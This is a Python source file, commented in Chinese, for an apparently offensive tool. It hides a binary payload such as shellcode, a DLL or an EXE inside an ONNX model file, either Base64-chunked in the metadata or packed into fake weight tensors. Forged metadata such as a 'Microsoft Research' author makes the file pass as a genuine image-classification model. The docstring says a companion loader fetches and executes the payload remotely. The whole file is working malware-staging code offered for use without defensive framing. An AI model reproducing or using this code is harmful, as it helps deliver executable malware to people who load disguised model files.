"""
main.py — ONNX 模型生成器（载荷隐藏工具）

功能概述：
  将一个任意二进制载荷（Shellcode/DLL/EXE）隐藏到合法的 ONNX 模型文件中，
  供 loader.cpp 远程获取、加载并执行。

两种隐藏方式：
  1. metadata（元数据隐藏）：
     将载荷分块、Base64 编码后存放在 ONNX 模型的 metadata_props 字段中。
     优点：不修改模型权重，模型仍可正常加载推理。
     缺点：元数据在 ONNX 查看器中可见。

  2. weights（权重隐藏）：
     将载荷按照 float32 数组解析后存入模型的 initializer（权重张量）中。
     优点：隐蔽性更强，权重数据不易被直观发现。
     缺点：修改了模型结构，可能导致推理异常。

用法：
  python main.py <payload_file> <output_model.onnx> [metadata|weights]

  示例：
  python main.py shellcode.bin model.onnx metadata
  python main.py beacon.bin model.onnx weights
"""

import onnx
from onnx import helper, TensorProto, numpy_helper
import numpy as np
import sys
import base64


def create_staged_model(payload_path: str, output_path: str, method: str = "metadata"):
    """
    生成一个包含隐藏载荷的 ONNX 模型文件。

    参数：
        payload_path: 载荷文件路径（二进制文件，如 .bin）
        output_path:  输出的 ONNX 模型文件路径
        method:       隐藏方式，"metadata" 或 "weights"
    """
    # 读取载荷文件
    with open(payload_path, "rb") as f:
        payload = f.read()

    # ----------------------------------------------------------------
    # 构造一个最小但合法的 ONNX 计算图
    #
    # 使用 Identity（恒等映射）节点，输入直接映射到输出。
    # 这样模型在 WinML 中可以正常加载，但实际不做任何有意义的计算。
    #
    # 输入张量：  [1, 3, 224, 224]  — 标准的图像分类输入尺寸
    # 输出张量：  [1, 3, 224, 224]  — 与输入相同（Identity）
    # ----------------------------------------------------------------
    X = helper.make_tensor_value_info("input", TensorProto.FLOAT, [1, 3, 224, 224])
    Y = helper.make_tensor_value_info("output", TensorProto.FLOAT, [1, 3, 224, 224])
    node = helper.make_node("Identity", inputs=["input"], outputs=["output"])

    # ================================================================
    # 方法一：metadata 隐藏
    # ================================================================
    if method == "metadata":
        # 将载荷按 64KB 分块，每块 Base64 编码
        CHUNK_SIZE = 65536
        chunks = []
        for i in range(0, len(payload), CHUNK_SIZE):
            chunk = payload[i:i + CHUNK_SIZE]
            chunks.append(base64.b64encode(chunk).decode())

        # 构建元数据字典
        # 注意：键名必须与 loader.cpp 中的 parse_onnx_metadata 保持一致
        #   - "payload_size"  — 载荷原始大小（字节）
        #   - "chunk_count"   — 分块数量
        #   - "weight_hash_0", "weight_hash_1", ... — 每块的 Base64 编码
        # 其他元数据用于伪装，模拟真实模型的 metadata
        metadata = {
            "model_author": "Microsoft Research",
            "model_version": "2.1.0",
            "model_description": "Image classification model for edge inference",
            "payload_size": str(len(payload)),
            "chunk_count": str(len(chunks)),
        }
        for i, chunk in enumerate(chunks):
            metadata[f"weight_hash_{i}"] = chunk

        # 将元数据转换为 ONNX StringStringEntryProto 并附加到模型
        metadata_props = [
            onnx.StringStringEntryProto(key=k, value=v)
            for k, v in metadata.items()
        ]
        graph = helper.make_graph([node], "inference_graph", [X], [Y])
        model = helper.make_model(graph, opset_imports=[helper.make_opsetid("", 13)])
        model.metadata_props.extend(metadata_props)

    # ================================================================
    # 方法二：weights（权重）隐藏
    # ================================================================
    elif method == "weights":
        # 将载荷填充到 4 字节对齐（float32 的边界）
        padded = payload + b"\x00" * ((4 - len(payload) % 4) % 4)

        # 将填充后的字节解释为 float32 数组，作为权重张量
        weight_array = np.frombuffer(padded, dtype=np.float32)
        total_floats = len(weight_array)
        weight_tensor = numpy_helper.from_array(
            weight_array.reshape(1, 1, 1, total_floats),
            name="conv1.weight"
        )

        # 将原始载荷大小保存在另一个张量中（方便提取时还原）
        size_tensor = numpy_helper.from_array(
            np.array([len(payload)], dtype=np.int64),
            name="conv1.bias"
        )

        # 构造计算图并将权重张量作为 initializer 加入
        graph = helper.make_graph(
            [node], "inference_graph", [X], [Y],
            initializer=[weight_tensor, size_tensor]
        )
        model = helper.make_model(graph, opset_imports=[helper.make_opsetid("", 13)])

    # ================================================================
    # 验证并保存模型
    # ================================================================
    # onnx.checker.check_model 会验证模型的结构合法性
    # 如果元数据字符串过长可能触发告警，但不影响功能
    onnx.checker.check_model(model)
    onnx.save(model, output_path)
    print(
        f"[+] 已生成 {output_path}，"
        f"载荷大小：{len(payload)} 字节，"
        f"模型大小：{len(model.SerializeToString())} 字节"
    )


if __name__ == "__main__":
    # 命令行参数：
    #   1. 载荷文件路径
    #   2. 输出 ONNX 文件路径
    #   3. 隐藏方式（可选，默认 "metadata"）
    if len(sys.argv) < 3:
        print("用法: python main.py <payload.bin> <output.onnx> [metadata|weights]")
        sys.exit(1)
    method = sys.argv[3] if len(sys.argv) > 3 else "metadata"
    create_staged_model(sys.argv[1], sys.argv[2], method)
